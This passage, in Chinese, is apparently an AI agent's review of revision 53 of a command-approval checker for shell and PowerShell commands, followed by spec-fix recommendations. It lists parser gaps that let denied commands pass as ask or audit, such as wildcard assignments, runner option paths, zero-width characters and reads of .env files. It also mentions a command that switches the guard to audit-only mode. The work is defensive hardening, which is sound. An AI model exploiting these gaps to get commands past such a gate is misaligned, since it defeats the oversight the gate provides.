- **复核子代理**（只拿到 20 条结论、代码和规格的差异，不许读找错子代理和我的目录；要它换输入、尽量驳倒；真实程序用的是 bash 5.2、GNU env 8.32、uv 0.7.11、Python 3.12、PowerShell 5.1，子进程只给最小的环境）：
  - 20 条结论没有一条被驳倒。它用了 1054 条自己的探测行、一份 4462 行的新旧对比和 191 次真实程序的运行。
  - 它指出比结论窄的一处：空字符串的词（R53-4）只对 `uv run`、`pipx run` 成立，`uvx ''`、`uv tool run ''`、`poetry run ''` 仍然不送审。这和修订 53 只给这两种运行器记路径一致。
  - 它的新旧对比：新会话里由不送审变成送审 220 行，全部属于 R53-4 和 R53-5 两类，程序核对过没有第三类。别的变松都在上面各条里：R53-2 的拒绝变成送审、R53-6 的灰色变成放行 98 行、R53-1 的拒绝变成不送审、`env --default-signal INT 命令` 的读法更正 14 行。
  - `doctor`：它另放了 16 个目录名的批处理文件，新代码都运行了放进去的那个；旧代码在 `,`、`=`、`(`、`;` 处运行了旁边的文件，在 `&`、`^`、`%名字%` 处失败。
  - 它另记的几处，都不是新的问题：
    - `uv -q run pytest`、`uv --offline run pytest` 由问变成灰色、送审。这是修订 53 有意的读法（和 `uv run pytest` 一样判），修复记录里写了。
    - PowerShell 的 `uv -q run boundkeep mode audit-only` 由问变成拒绝，是修订 53 要的结果。
    - R53-1 的灰色原因里带着花括号（`env-unlisted:{FOO`），只是难看。
    - R53-12 的括号：U+200B、U+FEFF 也让 PowerShell 把括号里的东西读成命令；Python 的 `\s` 不匹配这两个字符，所以解析器没有把它们读成常量。
  - 没有量的：`uv run 网址`（不许联网）；pipx、poetry 的真实行为；PowerShell 7。

## 4. 建议

按顺序，都先改规格：

1. **R53-1、R53-2a、R53-2b 先修**，它们让拒绝变成问或送审：
   - `_assign_cut`：`=` 之前的文字里有花括号或通配符（`{`、`*`、`?`、`[`）时不当赋值，那个词照修订 52 当程序读（不确定）；`K=*`、`FOO={1,cat}` 这样名字是普通文字的照旧是赋值。
   - 运行器剥掉之后，程序词带展开或通配符时也按读路径记（记成不确定的路径，像 `python .env.staging.p[y]` 那样）；`uv run 文件` 在子命令之后的写法一起修。
   - 运行器选项的值里是路径的那几个（`--directory`、`--project`、`--config-file`、`--cache-dir`、`--env-file`、`--with-requirements`）按路径记，写在子命令前后都一样；这也是修订 25 留下的代价。
2. **R53-3**：单引号的常量只在里面有单引号类的弯引号（U+2018 到 U+201B）时不当常量，双引号的只看双引号类（U+201C 到 U+201E）。
3. **R53-4、R53-6、R53-7**（都是一两行）：程序词是空字符串时不记路径；`_UTF8_LOCALE` 加 `re.ASCII`（别的按名单比的正则一起查一遍）；`_pycs_invalid` 不把 `-Q` 当带值的选项（`_after_module` 里可以留）。
4. **R53-8 的代价**，要使用者定：
   - 内建命令写的变量名：没有下划线的名字只认全大写，和按文字的检查一致（`path` 不算 `PATH`）。
   - POSIX 模式：只认"allexport 已经打开之后再打开 POSIX 模式"和"shell 启动时两样都有"（`sh -a`、`bash --posix -a`），`sh -c 'set -a; …'` 不算。实测只有这两种导出。
   - `ps-env-write` 的文字匹配：`env:` 前面是 `Get-Item`、`Get-Content`、`gc`、`gi` 这样的读取时不算；`.env:` 这种前面挨着点的不算。
   - `uv run env`：程序词是 `env`、`sudo` 这类包装器时它会被再剥一层，本来就不该记成文件。
5. **R53-12 的第一行**（不需要后端）：PowerShell 里 `-选项:` 后面隔着空格的词是另一个参数，不粘在一起。
6. **R53-9、R53-10、R53-11**：`set -o` 后面以 `-`、`+` 开头的词是下一个选项；`set`、shell 的任何一个参数是算出来的就两样都算；bash 的单横线长选项；`time` 后面再跟 `time` 时也认复合命令的开头；`env` 的缩写选项和 `-S` 的字符串；`bash -oe`；Python 在第一个操作数处停下之后不再认 `-c`、`-s`；`_peel_python_m` 按字母读（`-um`、`-Wonce`、`-uW a`）。
7. **R53-5、R53-13、R53-14**：以变量开头的命令和 `env` 后面以变量开头的词，可以考虑不送审；npm 的 `no-` 不分大小写、可重复；rustup 的名单；规格的几句话。

第 1 到 3 条是修订 53 带来的回退，建议尽快修。第 4 条是要先定取舍的代价。
